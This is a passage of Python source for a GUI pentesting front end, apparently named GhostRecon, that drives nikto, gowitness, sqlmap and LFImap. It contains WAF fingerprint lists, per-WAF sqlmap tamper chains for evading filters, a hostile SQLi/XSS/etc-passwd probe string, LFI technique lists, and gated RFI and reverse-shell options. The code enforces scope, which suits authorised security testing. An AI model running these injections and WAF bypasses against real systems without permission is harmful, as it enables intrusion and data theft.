            cmd += ["--api-token", self.wp_token.get().strip()]
        cmd = self.augment(cmd, "wpscan")
        self.update_status(f"wpscan {url} ...")
        self.run_stream(cmd, w)
        self.append(w, f"\n[+] Saved -> {out}\n")
        self.update_status("wpscan done.")

    # ---- Nikto ---- #
    def start_nikto(self):
        targets = [t for t in self._lines_from(self.nikto_input)
                   if is_host(re.sub(r'^https?://', '', t).split("/")[0].split(":")[0])]
        targets = self.scope_filter(targets, self.outputs["nikto"])
        if not targets:
            messagebox.showwarning("Input", "No valid in-scope hosts.")
            return
        self._launch(self.run_nikto, self.outputs["nikto"], (targets,))

    def run_nikto(self, targets):
        w = self.outputs["nikto"]
        if not self.require(w, "nikto"):
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', targets[0]).split("/")[0])
        for i, tgt in enumerate(targets, 1):
            if self.stop_requested:
                break
            self.update_status(f"nikto {i}/{len(targets)}: {tgt}")
            safe = sanitize_for_path(re.sub(r'^https?://', '', tgt))
            out = os.path.join(outdir, f"nikto_{safe}.txt")
            cmd = ["nikto", "-h", tgt, "-ask", "no", "-nointeractive",
                   "-Format", "txt", "-output", out]
            if self.nikto_ssl.get():
                cmd += ["-ssl"]
            if self.nikto_tuning.get().strip():
                cmd += ["-Tuning", self.nikto_tuning.get().strip()]
            if self._proxy_url():
                cmd += ["-useproxy", self._proxy_url()]
            for h in self._all_headers():
                cmd += ["-Add-header", h]
            self.append(w, f"\n=== nikto {tgt} ===\n")
            self.run_stream(cmd, w)
        self.append(w, f"\n[+] Nikto done -> {outdir}\n")
        self.update_status("nikto done.")

    # --- Screenshots (gowitness) ------------------------------------------ #
    def _build_screenshots_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="Screenshots")
        self.shots_input = self._mini_targets(
            tab, "URLs / hosts to screenshot (bare hosts get http:// and https:// tried):",
            [("Load live hosts",
              lambda: self._fill(self.shots_input, self.state.get("live_urls")
                                 or self.state["live_hosts"])),
             ("Load subdomains",
              lambda: self._fill(self.shots_input, self.state.get("subdomains")))])
        self.shots_fullpage = tk.BooleanVar(value=False)
        ttk.Checkbutton(tab, text="Full page", variable=self.shots_fullpage
                        ).grid(row=3, column=0, sticky="w", padx=4, pady=2)

        self.shots_adv = Advanced(tab)
        self.shots_adv.grid(row=4, column=0, columnspan=4, sticky="ew", padx=4)
        opt = ttk.Frame(self.shots_adv.body)
        opt.grid(row=0, column=0, sticky="w", pady=2)
        self.shots_threads = tk.IntVar(value=4)
        self.shots_timeout = tk.IntVar(value=20)
        self.shots_delay = tk.IntVar(value=3)
        for label, var, lo, hi in (("Threads:", self.shots_threads, 1, 32),
                                   ("Timeout (s):", self.shots_timeout, 5, 120),
                                   ("Delay (s):", self.shots_delay, 0, 15)):
            ttk.Label(opt, text=label).pack(side="left", padx=(0, 2))
            ttk.Spinbox(opt, from_=lo, to=hi, width=4, textvariable=var
                        ).pack(side="left", padx=(0, 10))
            self.shots_adv.track(var)
        only = ttk.Frame(self.shots_adv.body)
        only.grid(row=1, column=0, sticky="w", pady=2)
        ttk.Label(only, text="Only codes:").pack(side="left")
        self.shots_codes = ttk.Entry(only, width=14)
        self.shots_codes.pack(side="left", padx=4)
        ttk.Label(only, text="(e.g. 200,401,403; blank = all)", foreground="#888"
                  ).pack(side="left")
        self.shots_adv.track(self.shots_codes)

        bar = ttk.Frame(tab)
        bar.grid(row=5, column=0, columnspan=4, sticky="w", padx=4, pady=4)
        btn = ttk.Button(bar, text="Take screenshots", command=self.start_screenshots)
        btn.pack(side="left")
        self.run_buttons.append(btn)
        ttk.Button(bar, text="Open gallery (report server)",
                   command=self.open_shots_report).pack(side="left", padx=6)
        ttk.Button(bar, text="Open screenshots folder",
                   command=self.open_shots_folder).pack(side="left")
        self.outputs["shots"] = self._make_output(tab)

    @staticmethod
    def _chrome_path():
        for name in ("chromium", "chromium-browser", "google-chrome",
                     "google-chrome-stable"):
            p = shutil.which(name)
            if p:
                return p
        return None

    @staticmethod
    def _pin_default_port(target):
        """gowitness applies its port list (80,443) even to full URLs, so
        'https://x' would also be probed as 'https://x:80'. Pin the scheme's
        default port on URLs that lack one; leave bare hosts for gowitness to
        probe over http and https."""
        parts = urlsplit(target)
        if parts.scheme in ("http", "https") and parts.hostname and parts.port is None:
            port = 443 if parts.scheme == "https" else 80
            host = f"[{parts.hostname}]" if ":" in parts.hostname else parts.hostname
            netloc = (parts.netloc.rsplit("@", 1)[0] + "@" if "@" in parts.netloc
                      else "") + f"{host}:{port}"
            return parts._replace(netloc=netloc).geturl()
        return target

    def start_screenshots(self):
        targets = self.scope_filter(self._lines_from(self.shots_input),
                                    self.outputs["shots"])
        if not targets:
            messagebox.showwarning("Input", "No in-scope URLs/hosts to screenshot.")
            return
        self._launch(self.run_screenshots, self.outputs["shots"], (targets,))

    def run_screenshots(self, targets):
        w = self.outputs["shots"]
        if not self.require(w, "gowitness"):
            return
        chrome = self._chrome_path()
        if not chrome:
            self.append(w, "[!] No Chromium/Chrome found — gowitness needs one. "
                           "Install with: sudo apt install chromium\n")
            return
        outdir = self.state["outdir"] or self._new_outdir(
            re.sub(r'^https?://', '', targets[0]).split("/")[0])
        shots = os.path.join(outdir, "screenshots")
        os.makedirs(shots, exist_ok=True)
        db = os.path.join(outdir, "gowitness.sqlite3")
        jsonl = os.path.join(outdir, "gowitness.jsonl")
        tfile = os.path.join(outdir, "screenshot_targets.txt")
        with open(tfile, "w") as f:
            f.write("\n".join(self._pin_default_port(t) for t in targets) + "\n")

        cmd = ["gowitness", "--no-log-color", "scan", "file", "-f", tfile,
               "-s", shots, "--write-db", "--write-db-uri", f"sqlite://{db}",
               "--write-jsonl", "--write-jsonl-file", jsonl,
               "-t", str(self.shots_threads.get()), "-T", str(self.shots_timeout.get()),
               "--delay", str(self.shots_delay.get()), "--chrome-path", chrome,
               # gorod, not the default chromedp: with Chromium 150 chromedp's
               # capture call intermittently hangs until timeout (page loads,
               # title is read, but no screenshot); gorod was reliable.
               "--driver", "gorod"]
        if self.shots_fullpage.get():
            cmd += ["--screenshot-fullpage"]
        codes = [c for c in re.split(r'[,\s]+', self.shots_codes.get().strip())
                 if c.isdigit()]
        if codes:
            cmd += ["--http-code-filter", ",".join(codes)]
        # Global request settings: Burp proxy, headers/cookie, browser UA.
        if self._proxy_url():
            cmd += ["--chrome-proxy", self._proxy_url()]
        for h in self._all_headers():
            name, _, value = h.partition(":")
            if name.strip().lower() == "user-agent":
                cmd += ["--chrome-user-agent", value.strip()]
            else:
                cmd += ["--chrome-header", h]

        n = len(targets)
        self.append(w, f"--- gowitness: {n} target(s), {self.shots_threads.get()} "
                       f"thread(s) · {self.proxy_summary()} ---\n")
        self.update_status(f"gowitness: screenshotting {n} target(s) ...")
        self.run_stream(cmd, w)
        self.state["shots_dir"] = outdir
        self._shots_summary(w, jsonl, shots, n)

    def _shots_summary(self, w, jsonl, shots, n_targets):
        """Summarize gowitness' JSONL results: one line per page, sorted by status."""
        rows = []
        try:
            with open(jsonl) as f:
                for ln in f:
                    try:
                        j = json.loads(ln)
                    except ValueError:
                        continue
                    tech = ", ".join(t.get("value", "") for t in
                                     (j.get("technologies") or []) if t.get("value"))
                    rows.append((j.get("response_code") or 0, j.get("url", ""),
                                 (j.get("title") or "").strip(),
                                 bool(j.get("failed")), tech))
        except OSError:
            pass
        n_png = len([f for f in os.listdir(shots)
                     if f.lower().endswith((".jpeg", ".jpg", ".png"))]) \
            if os.path.isdir(shots) else 0
        if not rows:
            self.append(w, f"\n[!] No results recorded ({n_png} screenshot file(s)). "
                           "Check the log above for Chrome/network errors.\n")
            return
        ok = [r for r in rows if not r[3]]
        self.append(w, f"\n=== {len(ok)} page(s) captured from {n_targets} target(s), "
                       f"{n_png} screenshot(s) ===\n"
                       "    (targets with no line below were unreachable or filtered)\n")
        for code, url, title, failed, tech in sorted(rows,
                                                     key=lambda r: (r[3], r[0], r[1])):
            tag = "FAIL" if failed else str(code)
            line = f"  [{tag:>4}] {url}"
            if title:
                line += f"  — {title[:70]}"
            if tech:
                line += f"  [{tech[:60]}]"
            self.append(w, line + "\n")
        self.append(w, f"\n[+] Screenshots: {shots}\n"
                       "    'Open gallery' browses them with titles, tech & headers.\n")
        self.update_status(f"gowitness done: {len(ok)} page(s) captured.")

    def _shots_paths(self):
        d = self.state.get("shots_dir")
        if not d:
            return None
        return d, os.path.join(d, "gowitness.sqlite3"), os.path.join(d, "screenshots")

    def open_shots_folder(self):
        p = self._shots_paths()
        if not p or not os.path.isdir(p[2]):
            messagebox.showinfo("Screenshots", "No screenshots yet — run them first.")
            return
        subprocess.Popen(["xdg-open", p[2]], stdout=subprocess.DEVNULL,
                         stderr=subprocess.DEVNULL)

    def open_shots_report(self):
        """Serve the latest run's gallery with `gowitness report server` on a free
        localhost port and open it in the browser. Restarts if already running."""
        p = self._shots_paths()
        if not p or not os.path.exists(p[1]):
            messagebox.showinfo("Screenshots", "No gowitness results yet — run "
                                               "'Take screenshots' first.")
            return
        if not self.has_tool("gowitness"):
            messagebox.showwarning("Screenshots", "gowitness is not installed.")
            return
        self._stop_shots_server()
        import socket
        import webbrowser
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            port = s.getsockname()[1]
        self._shots_server = subprocess.Popen(
            ["gowitness", "--no-log-color", "report", "server", "--host", "127.0.0.1",
             "--port", str(port), "--db-uri", f"sqlite://{p[1]}",
             "--screenshot-path", p[2]],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        url = f"http://127.0.0.1:{port}/"
        self.append(self.outputs["shots"], f"[+] Gallery served at {url} "
                                           "(stops when GhostRecon closes)\n")
        # give the server a moment to bind before the browser hits it
        self.master.after(1500, lambda: webbrowser.open(url))

    def _stop_shots_server(self):
        srv = getattr(self, "_shots_server", None)
        if srv and srv.poll() is None:
            srv.terminate()
            try:
                srv.wait(timeout=5)
            except subprocess.TimeoutExpired:
                srv.kill()
        self._shots_server = None

    # ================================================================== #
    # Active testing pages (SQLMap · LFImap · Dalfox)
    # ================================================================== #
    # Parameter names that frequently carry SQL injection.
    SQL_PARAM_HINTS = {
        "id", "uid", "pid", "cid", "sid", "eid", "gid", "tid", "itemid", "item",
        "productid", "product", "cat", "category", "catid", "page", "pageid", "p",
        "news", "newsid", "article", "articleid", "sort", "order", "orderby",
        "sortby", "user", "userid", "username", "account", "number", "no", "num",
        "year", "month", "day", "view", "query", "q", "search", "keyword", "key",
        "s", "ref", "lang", "report", "sel", "select", "type", "mode", "action",
        "do", "func", "option", "group", "filter", "from", "to", "start", "limit",
        "offset", "email", "name", "title", "code", "token", "file",
    }

    # Passive/active WAF fingerprints -> (name, [lowercase needles in headers+body]).
    WAF_SIGNATURES = [
        ("Cloudflare", ["cf-ray", "cloudflare", "__cfduid", "cf_clearance",
                        "cf-cache-status", "cf-mitigated"]),
        ("Imperva/Incapsula", ["incap_ses", "visid_incap", "x-iinfo",
                               "incapsula", "x-cdn: incapsula"]),
        ("Akamai", ["akamaighost", "x-akamai", "akamai"]),
        ("Sucuri", ["x-sucuri", "sucuri/cloudproxy", "sucuri"]),
        ("F5 BIG-IP ASM", ["bigipserver", "x-waf-event", "big-ip", "bigip"]),
        ("AWS WAF", ["x-amzn-waf", "aws-waf-token"]),   # not ELB/CloudFront/API GW ids
        ("ModSecurity", ["mod_security", "modsecurity", "libmodsecurity",
                         "this error was generated by mod_security"]),
        ("Barracuda", ["barra_counter_session", "barracuda"]),
        ("FortiWeb", ["fortiwafsid", "fortiweb", "fortigate"]),
        ("DDoS-Guard", ["ddos-guard", "__ddg"]),
        ("StackPath", ["stackpath"]),
        ("Wordfence", ["wordfence", "generated by wordfence"]),
        ("Reblaze", ["rbzid", "reblaze"]),
    ]
    # sqlmap --tamper chains tuned per WAF (all are real tamper scripts).
    WAF_TAMPER = {
        "Cloudflare": "space2comment,charencode,randomcase",
        "Imperva/Incapsula": "space2comment,between,percentage,randomcase",
        "Akamai": "space2randomblank,randomcase,charencode",
        "Sucuri": "space2comment,randomcase,charencode",
        "F5 BIG-IP ASM": "space2hash,randomcase,charencode",
        "AWS WAF": "charencode,space2comment,randomcase",
        "ModSecurity": "between,randomcase,space2comment,modsecurityversioned",
        "Barracuda": "space2hash,randomcase",
        "FortiWeb": "space2comment,randomcase,charencode",
        "DDoS-Guard": "space2comment,randomcase",
        "StackPath": "space2comment,charencode,randomcase",
        "Wordfence": "space2comment,randomcase",
        "Reblaze": "space2comment,charencode,randomcase",
        "Generic/Unknown WAF": "between,space2comment,randomcase",
    }
    # LFImap local-only techniques: code -> (flag, label, default-on). None of
    # these reach out-of-band; the callback vectors live in a separate, gated set.
    LFI_LOCAL_TECHNIQUES = {
        "heur":   ("-heur", "Heuristics", True),
        "filter": ("-f", "PHP filter", True),
        "input":  ("-i", "php://input", True),
        "data":   ("-d", "data://", True),
        "expect": ("-e", "expect://", False),
        "file":   ("-file", "file://", True),
        "trunc":  ("-t", "Truncation", False),
        "cmd":    ("-c", "Cmd polyglot", True),
    }

    def _choose_file(self, var, filetypes, title="Choose a file"):
        path = filedialog.askopenfilename(title=title, filetypes=filetypes)
        if path:
            var.set(path)

    def _active_scope_ok(self, host, w):
        if not host:
            return True
        return bool(self.scope_filter([host], w))

    def _scope_filter_file(self, path, w):
        """Scope-filter a URL-per-line file that a tool reads itself (sqlmap -m,
        lfimap -F, dalfox file), which would otherwise bypass enforcement.
        Returns the path to pass on (a filtered temp copy if anything was
        dropped), or None if nothing in it is in scope."""
        if not (self.scope_enforce.get() and self.scope["in_pats"]):
            return path
        try:
            with open(path, errors="replace") as f:
                lines = [ln.strip() for ln in f
                         if ln.strip() and not ln.lstrip().startswith("#")]
        except OSError as e:
            self.append(w, f"[!] Could not read {path}: {e}\n")
            return None
        kept = self.scope_filter(lines, w)
        if not kept:
            return None
        return path if len(kept) == len(lines) else self._tmp_list(kept)

    # ---- shared analysis helpers ---- #
    def _http_capture(self, url, timeout=12):
        """Return (status_code, headers+body lowercased) for a single request,
        honouring the global proxy/headers. ('', '') on error."""
        cmd = ["curl", "-s", "-k", "-i", "--max-time", str(timeout)]
        if self._proxy_url():
            cmd += ["-x", self._proxy_url()]
        for h in self._all_headers():
            cmd += ["-H", h]
        cmd.append(url)
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=timeout + 3)
        except (subprocess.SubprocessError, OSError):
            return "", ""
        blob = r.stdout
        m = re.search(r'HTTP/\d(?:\.\d)?\s+(\d{3})', blob)
        return (m.group(1) if m else ""), blob.lower()

    def _match_waf(self, blob):
        if not blob:
            return None
        # Signature words are only trusted in the response headers/cookies: a
        # page that merely mentions "cloudflare" or "akamai" in its text
        # (docs, a blog post, a CDN <script> URL) isn't behind that WAF. The
        # body is checked only for actual block-page phrases.
        head, _, body = blob.replace("\r\n", "\n").partition("\n\n")
        for name, needles in self.WAF_SIGNATURES:
            if any(n in head for n in needles):
                return name
        for name, phrases in self.WAF_BLOCK_PAGES:
            if any(p in body for p in phrases):
                return name
        return None

    # Phrases that only appear on a WAF's own block page (lowercase).
    WAF_BLOCK_PAGES = [
        ("Cloudflare", ["attention required! | cloudflare", "cf-error-details",
                        "sorry, you have been blocked"]),
        ("Imperva/Incapsula", ["incapsula incident id", "_incapsula_resource"]),
        ("Akamai", ["access denied</h1>\nyou don't have permission to access",
                    "reference&#32;&#35;"]),
        ("Sucuri", ["sucuri website firewall - access denied"]),
        ("ModSecurity", ["this error was generated by mod_security"]),
        ("Wordfence", ["generated by wordfence", "your access to this site has been "
                                                 "limited by the site owner"]),
        ("FortiWeb", ["fortiweb_block", "server unavailable!</h1>"]),
    ]

    def _waf_detect(self, url, w):
        """Fingerprint a WAF passively, then actively with a hostile probe."""
        self.append(w, "[*] WAF detection ...\n")
        b_status, b_blob = self._http_capture(url)
        name = self._match_waf(b_blob)
        if name:
            self.append(w, f"    [waf] passive signature -> {name}\n")
            return name
        sep = "&" if "?" in url else "?"
        payload = quote("1' OR '1'='1 UNION SELECT NULL-- -"
                        "<script>alert(1)</script>../../../etc/passwd")
        m_status, m_blob = self._http_capture(url + sep + "gr_probe=" + payload)
        name = self._match_waf(m_blob)
        if name:
            self.append(w, f"    [waf] active signature -> {name}\n")
            return name
        block = {"403", "406", "429", "501", "419", "494", "999", "503", "418"}
        if m_status in block and b_status not in block:
            self.append(w, f"    [waf] hostile probe blocked ({m_status}, baseline "
                           f"{b_status or '?'}) -> Generic/Unknown WAF\n")
            return "Generic/Unknown WAF"
        self.append(w, "    [waf] none detected.\n")
        return None

    def _extract_params(self, url, data=""):
        """List (name, value, where) for query-string and body parameters."""
        out = []
        try:
            q = urlsplit(url if url.startswith("http") else "http://" + url).query
        except Exception:
            q = ""
        out += [(k, v, "GET") for k, v in parse_qsl(q, keep_blank_values=True)]
        dt = (data or "").strip()
        if dt.startswith("{"):
            try:
                for k, v in json.loads(dt).items():
                    out.append((k, str(v), "JSON"))
            except Exception:
                pass
        elif dt:
            out += [(k, v, "POST") for k, v in parse_qsl(dt, keep_blank_values=True)]
        return out

    def _likely_sql_params(self, params):
        """Rank parameters that look injectable (known name, numeric, or id-ish)."""
        res, seen = [], set()
        for name, val, _where in params:
            lname = name.lower()
            hit = (lname in self.SQL_PARAM_HINTS
                   or bool(re.fullmatch(r'-?\d+', (val or "").strip()))
                   or bool(re.search(r'(id|cat|user|order|sort|page|item|'
                                     r'num|key|name|search|query)', lname)))
            if hit and name not in seen:
                seen.add(name)
                res.append(name)
        return res

    def _parse_request_file(self, path):
        """Best-effort parse of a raw HTTP request file (Burp 'Save item')."""
        try:
            raw = open(path, "r", errors="replace").read()
        except OSError:
            return None
        lines = raw.splitlines()
        if not lines:
            return None
        m = re.match(r'([A-Z]+)\s+(\S+)\s+HTTP', lines[0])
        if not m:
            return None
        method, target = m.group(1), m.group(2)
        headers, body_idx = {}, None
        for i in range(1, len(lines)):
            if lines[i] == "":
                body_idx = i + 1
                break
            if ":" in lines[i]:
                hk, _, hv = lines[i].partition(":")
                headers[hk.strip().lower()] = hv.strip()
        host = headers.get("host", "")
        data = "\n".join(lines[body_idx:]).strip() if body_idx else ""
        if target.startswith("http"):
            url = target
        else:
            scheme = "http" if ":80" in host else "https"
            url = f"{scheme}://{host}{target}"
        return {"method": method, "url": url, "data": data,
                "host": host.split(":")[0]}

    # ---- SQLMap ---- #
    def _build_sqlmap_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="SQLi · SQLMap")
        tab.columnconfigure(1, weight=1)
        ttk.Label(tab, text="Target URL (include params for GET, e.g. "
                            "https://site/view?id=1):").grid(
            row=0, column=0, columnspan=3, sticky="w", padx=4, pady=(4, 0))
        self.sqlmap_url = ttk.Entry(tab)
        self.sqlmap_url._gr_input = True
        self.sqlmap_url.grid(row=1, column=0, columnspan=3, sticky="ew", padx=4, pady=2)
        mrow = ttk.Frame(tab)
        mrow.grid(row=2, column=0, columnspan=3, sticky="ew", padx=4)
        ttk.Label(mrow, text="Method:").pack(side="left")
        self.sqlmap_method = ttk.Combobox(mrow, state="readonly", width=6,
                                          values=["GET", "POST"])
        self.sqlmap_method.set("GET")
        self.sqlmap_method.pack(side="left", padx=4)
        ttk.Label(mrow, text="POST data / JSON body:").pack(side="left", padx=(8, 2))
        self.sqlmap_data = ttk.Entry(mrow)
        self.sqlmap_data.pack(side="left", fill="x", expand=True)
        frow = ttk.LabelFrame(tab, text="…or load from file", padding=6)
        frow.grid(row=3, column=0, columnspan=3, sticky="ew", padx=4, pady=4)
        frow.columnconfigure(1, weight=1)
        ttk.Label(frow, text="Request file (-r):").grid(row=0, column=0, sticky="w")
        self.sqlmap_reqfile = tk.StringVar()
        ttk.Entry(frow, textvariable=self.sqlmap_reqfile).grid(row=0, column=1,
                                                               sticky="ew", padx=4)
        ttk.Button(frow, text="Browse…", command=lambda: self._choose_file(
            self.sqlmap_reqfile, [("HTTP request", "*.txt *.req *.http"),
                                  ("All files", "*")],
            "Choose a saved HTTP request")).grid(row=0, column=2)
        ttk.Label(frow, text="Bulk URL file (-m):").grid(row=1, column=0, sticky="w")
        self.sqlmap_bulk = tk.StringVar()
        ttk.Entry(frow, textvariable=self.sqlmap_bulk).grid(row=1, column=1,
                                                            sticky="ew", padx=4)
        ttk.Button(frow, text="Browse…", command=lambda: self._choose_file(
            self.sqlmap_bulk, [("URL list", "*.txt"), ("All files", "*")],
            "Choose a URL list")).grid(row=1, column=2)
        o1 = ttk.Frame(tab)
        o1.grid(row=4, column=0, columnspan=3, sticky="w", padx=4, pady=2)
        ttk.Label(o1, text="Level:").pack(side="left")
        self.sqlmap_level = tk.IntVar(value=1)
        ttk.Spinbox(o1, from_=1, to=5, width=4,
                    textvariable=self.sqlmap_level).pack(side="left", padx=4)
        ttk.Label(o1, text="Risk:").pack(side="left")
        self.sqlmap_risk = tk.IntVar(value=1)
        ttk.Spinbox(o1, from_=1, to=3, width=4,
                    textvariable=self.sqlmap_risk).pack(side="left", padx=4)
        self.sqlmap_autoparam = tk.BooleanVar(value=True)
        ttk.Checkbutton(o1, text="Auto-pick likely params (-p)",
                        variable=self.sqlmap_autoparam).pack(side="left", padx=6)
        self.sqlmap_waf = tk.BooleanVar(value=True)
        ttk.Checkbutton(o1, text="WAF detect + adapt tamper",
                        variable=self.sqlmap_waf).pack(side="left")
        self.sqlmap_adv = Advanced(tab)
        self.sqlmap_adv.grid(row=5, column=0, columnspan=3, sticky="ew", padx=4)
        self.sqlmap_adv.body.columnconfigure(0, weight=1)
        o2 = ttk.Frame(self.sqlmap_adv.body)
        o2.grid(row=0, column=0, sticky="w", pady=2)
        self.sqlmap_dbs = tk.BooleanVar(value=True)
        self.sqlmap_banner = tk.BooleanVar(value=True)
        self.sqlmap_curuser = tk.BooleanVar(value=False)
        self.sqlmap_randagent = tk.BooleanVar(value=True)
        ttk.Checkbutton(o2, text="--dbs", variable=self.sqlmap_dbs).pack(side="left")
        ttk.Checkbutton(o2, text="--banner",
                        variable=self.sqlmap_banner).pack(side="left", padx=6)
        ttk.Checkbutton(o2, text="--current-user",
                        variable=self.sqlmap_curuser).pack(side="left")
        ttk.Checkbutton(o2, text="--random-agent",
                        variable=self.sqlmap_randagent).pack(side="left", padx=6)
        o3 = ttk.Frame(self.sqlmap_adv.body)
        o3.grid(row=1, column=0, sticky="ew", pady=2)
        ttk.Label(o3, text="Extra args:").pack(side="left")
        self.sqlmap_extra = ttk.Entry(o3)
        self.sqlmap_extra.pack(side="left", fill="x", expand=True, padx=4)
        for item in (self.sqlmap_dbs, self.sqlmap_banner, self.sqlmap_curuser,
                     self.sqlmap_randagent, self.sqlmap_extra):
            self.sqlmap_adv.track(item)
        btn = ttk.Button(tab, text="Run SQLMap", command=self.start_sqlmap)
        btn.grid(row=7, column=0, sticky="w", padx=4, pady=4)
        self.run_buttons.append(btn)
        self.outputs["sqlmap"] = self._make_output(tab)

    def start_sqlmap(self):
        reqfile = self.sqlmap_reqfile.get().strip()
        bulk = self.sqlmap_bulk.get().strip()
        url = self.sqlmap_url.get().strip()
        if not (reqfile or bulk or url):
            messagebox.showwarning("Input", "Provide a URL, a request file, or a bulk URL file.")
            return
        if reqfile and not os.path.isfile(reqfile):
            messagebox.showwarning("Input", "Request file not found.")
            return
        if bulk and not os.path.isfile(bulk):
            messagebox.showwarning("Input", "Bulk URL file not found.")
            return
        if url and not reqfile and not bulk and not is_url(url):
            messagebox.showwarning("Input", "Enter a valid target URL.")
            return
        self._launch(self.run_sqlmap, self.outputs["sqlmap"], ())

    def run_sqlmap(self):
        w = self.outputs["sqlmap"]
        if not self.require(w, "sqlmap"):
            return
        reqfile = self.sqlmap_reqfile.get().strip()
        bulk = self.sqlmap_bulk.get().strip()
        url = self.sqlmap_url.get().strip()
        data = self.sqlmap_data.get().strip()
        method = self.sqlmap_method.get()
        # Resolve an absolute URL + body for pre-analysis (params, WAF).
        an_url, an_data, host = "", data, ""
        if url:
            an_url = url if url.startswith("http") else "http://" + url
            host = urlsplit(an_url).hostname or ""
        elif reqfile:
            parsed = self._parse_request_file(reqfile)
            if parsed:
                an_url, an_data, host = parsed["url"], parsed["data"], parsed["host"]
        if host and not self._active_scope_ok(host, w):
            self.append(w, f"[scope] {host} is out of scope — aborting.\n")
            return
        outdir = self.state["outdir"] or self._new_outdir(host or "sqlmap")
        cmd = ["sqlmap", "--batch", "--disable-coloring"]
        if reqfile:
            cmd += ["-r", reqfile]
        elif bulk:
            bulk = self._scope_filter_file(bulk, w)
            if not bulk:
                self.append(w, "[scope] No in-scope URLs in the bulk file — aborting.\n")
                return
            cmd += ["-m", bulk]
        else:
            cmd += ["-u", an_url]
            if data:
                cmd += ["--data", data]
            elif method == "POST":
                self.append(w, "[!] POST selected but no data given; sqlmap will test as GET.\n")
        # Automatic SQL-parameter detection -> focus sqlmap with -p.
        if self.sqlmap_autoparam.get() and not bulk and (an_url or an_data):
            params = self._extract_params(an_url, an_data)
            if params:
                self.append(w, "[*] Parameters seen: "
                            + ", ".join(f"{n} ({wh})" for n, _v, wh in params) + "\n")
                likely = self._likely_sql_params(params)
                if likely:
                    self.append(w, f"[*] Likely-injectable -> testing with -p {','.join(likely)}\n")
                    cmd += ["-p", ",".join(likely)]
                else:
                    self.append(w, "[*] No stand-out params; letting sqlmap test them all.\n")
            else:
                self.append(w, "[*] No URL/body params found; sqlmap will auto-discover.\n")
        # WAF detection -> adapt tamper scripts to the detected WAF.
        waf = None
        if self.sqlmap_waf.get() and an_url.startswith("http"):
            waf = self._waf_detect(an_url, w)
        if waf:
            tamper = self.WAF_TAMPER.get(waf, self.WAF_TAMPER["Generic/Unknown WAF"])
            self.append(w, f"[+] {waf} -> --tamper={tamper} (+ --random-agent --delay 1)\n")
            cmd += ["--tamper", tamper, "--random-agent", "--delay", "1"]
        elif self.sqlmap_randagent.get():
            cmd += ["--random-agent"]
        cmd += ["--level", str(self.sqlmap_level.get()),
                "--risk", str(self.sqlmap_risk.get())]
        if self.sqlmap_dbs.get():
            cmd += ["--dbs"]
        if self.sqlmap_banner.get():
            cmd += ["--banner"]
        if self.sqlmap_curuser.get():
            cmd += ["--current-user"]
        cmd += ["--output-dir", outdir]
        extra = self.sqlmap_extra.get().strip()
        if extra:
            try:
                cmd += shlex.split(extra)
            except ValueError:
                cmd += extra.split()
        cmd = self.augment(cmd, "sqlmap")
        self.update_status("sqlmap running ...")
        self.run_stream(cmd, w)
        self.append(w, f"\n[+] sqlmap finished -> {outdir}\n")
        self.update_status("sqlmap done.")

    # ---- LFImap ---- #
    def _build_lfimap_subtab(self, nb):
        tab = ttk.Frame(nb, padding=8)
        nb.add(tab, text="LFI · LFImap")
        tab.columnconfigure(1, weight=1)
        ttk.Label(tab, text="Target URL (mark the test point with PWN, e.g. "
                            ".../page.php?file=PWN):").grid(
            row=0, column=0, columnspan=3, sticky="w", padx=4, pady=(4, 0))
        self.lfi_url = ttk.Entry(tab)
        self.lfi_url._gr_input = True
        self.lfi_url.grid(row=1, column=0, columnspan=3, sticky="ew", padx=4, pady=2)
        mrow = ttk.Frame(tab)
        mrow.grid(row=2, column=0, columnspan=3, sticky="ew", padx=4)
        ttk.Label(mrow, text="Method:").pack(side="left")
        self.lfi_method = ttk.Combobox(mrow, state="readonly", width=7,
                                       values=["GET", "POST"])
        self.lfi_method.set("GET")
        self.lfi_method.pack(side="left", padx=4)
        ttk.Label(mrow, text="POST data:").pack(side="left", padx=(8, 2))
        self.lfi_data = ttk.Entry(mrow)
        self.lfi_data.pack(side="left", fill="x", expand=True)
        frow = ttk.LabelFrame(tab, text="…or load from file", padding=6)
        frow.grid(row=3, column=0, columnspan=3, sticky="ew", padx=4, pady=4)
        frow.columnconfigure(1, weight=1)
        ttk.Label(frow, text="Request file (-R):").grid(row=0, column=0, sticky="w")
        self.lfi_reqfile = tk.StringVar()
        ttk.Entry(frow, textvariable=self.lfi_reqfile).grid(row=0, column=1,
                                                            sticky="ew", padx=4)
        ttk.Button(frow, text="Browse…", command=lambda: self._choose_file(
            self.lfi_reqfile, [("HTTP request", "*.txt *.req *.http"),
                               ("All files", "*")],
            "Choose a saved HTTP request")).grid(row=0, column=2)
        ttk.Label(frow, text="URL list (-F):").grid(row=1, column=0, sticky="w")
        self.lfi_urlfile = tk.StringVar()
        ttk.Entry(frow, textvariable=self.lfi_urlfile).grid(row=1, column=1,
                                                            sticky="ew", padx=4)
        ttk.Button(frow, text="Browse…", command=lambda: self._choose_file(
            self.lfi_urlfile, [("URL list", "*.txt"), ("All files", "*")],
            "Choose a URL list")).grid(row=1, column=2)
        tech = ttk.LabelFrame(tab, text="Local inclusion techniques (no callbacks)",
                              padding=6)
        tech.grid(row=4, column=0, columnspan=3, sticky="ew", padx=4, pady=4)
        self.lfi_tech = {}
        for i, (code, (_flag, label, default)) in enumerate(
                self.LFI_LOCAL_TECHNIQUES.items()):
            var = tk.BooleanVar(value=default)
            self.lfi_tech[code] = var
            ttk.Checkbutton(tech, text=label, variable=var).grid(
                row=i // 5, column=i % 5, sticky="w", padx=(3, 10))
        self.lfi_adv = Advanced(tab)
        self.lfi_adv.grid(row=5, column=0, columnspan=3, sticky="ew", padx=4)
        self.lfi_adv.body.columnconfigure(0, weight=1)
        cbf = ttk.LabelFrame(self.lfi_adv.body, text="External callback vectors "
                                       "(require Settings opt-in)", padding=6)
        cbf.grid(row=0, column=0, sticky="ew", pady=(0, 4))
        cbf.columnconfigure(2, weight=1)
        self.lfi_rfi = tk.BooleanVar(value=False)
        self.lfi_revshell = tk.BooleanVar(value=False)
        self.lfi_cb_rfi = ttk.Checkbutton(cbf, text="RFI (-r)", variable=self.lfi_rfi)
        self.lfi_cb_rfi.grid(row=0, column=0, sticky="w")
